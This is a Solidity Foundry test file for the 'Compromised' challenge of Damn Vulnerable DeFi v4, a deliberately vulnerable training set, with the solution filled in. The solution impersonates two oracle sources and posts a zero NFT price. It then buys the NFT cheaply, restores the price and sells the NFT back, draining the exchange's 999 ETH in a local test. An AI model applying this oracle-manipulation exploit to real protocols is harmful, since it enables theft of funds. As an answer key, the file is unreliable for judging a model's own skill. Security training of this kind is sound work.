// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {VmSafe} from "forge-std/Vm.sol";

import {TrustfulOracle} from "../../src/compromised/TrustfulOracle.sol";
import {TrustfulOracleInitializer} from "../../src/compromised/TrustfulOracleInitializer.sol";
import {Exchange} from "../../src/compromised/Exchange.sol";
import {DamnValuableNFT} from "../../src/DamnValuableNFT.sol";

contract CompromisedChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant EXCHANGE_INITIAL_ETH_BALANCE = 999 ether;
    uint256 constant INITIAL_NFT_PRICE = 999 ether;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 0.1 ether;
    uint256 constant TRUSTED_SOURCE_INITIAL_ETH_BALANCE = 2 ether;


    address[] sources = [
        0x188Ea627E3531Db590e6f1D71ED83628d1933088,
        0xA417D473c40a4d42BAd35f147c21eEa7973539D8,
        0xab3600bF153A316dE44827e2473056d56B774a40
    ];
    string[] symbols = ["DVNFT", "DVNFT", "DVNFT"];
    uint256[] prices = [INITIAL_NFT_PRICE, INITIAL_NFT_PRICE, INITIAL_NFT_PRICE];

    TrustfulOracle oracle;
    Exchange exchange;
    DamnValuableNFT nft;

    modifier checkSolved() {
        _;
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);

        // Initialize balance of the trusted source addresses
        for (uint256 i = 0; i < sources.length; i++) {
            vm.deal(sources[i], TRUSTED_SOURCE_INITIAL_ETH_BALANCE);
        }

        // Player starts with limited balance
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);

        // Deploy the oracle and setup the trusted sources with initial prices
        oracle = (new TrustfulOracleInitializer(sources, symbols, prices)).oracle();

        // Deploy the exchange and get an instance to the associated ERC721 token
        exchange = new Exchange{value: EXCHANGE_INITIAL_ETH_BALANCE}(address(oracle));
        nft = exchange.token();

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        for (uint256 i = 0; i < sources.length; i++) {
            assertEq(sources[i].balance, TRUSTED_SOURCE_INITIAL_ETH_BALANCE);
        }
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
        assertEq(nft.owner(), address(0)); // ownership renounced
        assertEq(nft.rolesOf(address(exchange)), nft.MINTER_ROLE());
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_compromised() public checkSolved {
        // 1) As two compromised oracle sources, push the price of DVNFT to 0
        vm.startPrank(sources[0]);
        oracle.postPrice("DVNFT", 0);
        vm.stopPrank();

        vm.startPrank(sources[1]);
        oracle.postPrice("DVNFT", 0);
        vm.stopPrank();

        // Now median price = 0 (prices: [0, 0, 999 ether])

        // 2) As the player, buy one NFT for almost free
        vm.startPrank(player);
        uint256 tokenId = exchange.buyOne{value: PLAYER_INITIAL_ETH_BALANCE}();
        // Player gets almost all ETH back since price is 0

        vm.stopPrank();

        // 3) Restore / raise the price back to the original HIGH value (999 ETH)
        vm.startPrank(sources[0]);
        oracle.postPrice("DVNFT", INITIAL_NFT_PRICE);
        vm.stopPrank();

        vm.startPrank(sources[1]);
        oracle.postPrice("DVNFT", INITIAL_NFT_PRICE);
        vm.stopPrank();
        // Now prices are [999, 999, 999] again; median = 999 ETH

        // 4) As the player, approve the exchange to transfer the NFT and sell it back at 999 ETH
        vm.startPrank(player);
        nft.approve(address(exchange), tokenId);
        exchange.sellOne(tokenId);

        // At this point, the exchange has paid 999 ETH to the player and is drained to 0.

        // 5) Send the rescued ETH (the 999 from the exchange) to the recovery account.
        // Player started with 0.1 ETH and now has ~999.1; we only transfer the 999 from the exchange.
        payable(recovery).transfer(EXCHANGE_INITIAL_ETH_BALANCE);

        vm.stopPrank();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Exchange doesn't have ETH anymore
        assertEq(address(exchange).balance, 0);

        // ETH was deposited into the recovery account
        assertEq(recovery.balance, EXCHANGE_INITIAL_ETH_BALANCE);

        // Player must not own any NFT
        assertEq(nft.balanceOf(player), 0);

        // NFT price didn't change
        assertEq(oracle.getMedianPrice("DVNFT"), INITIAL_NFT_PRICE);
    }
}
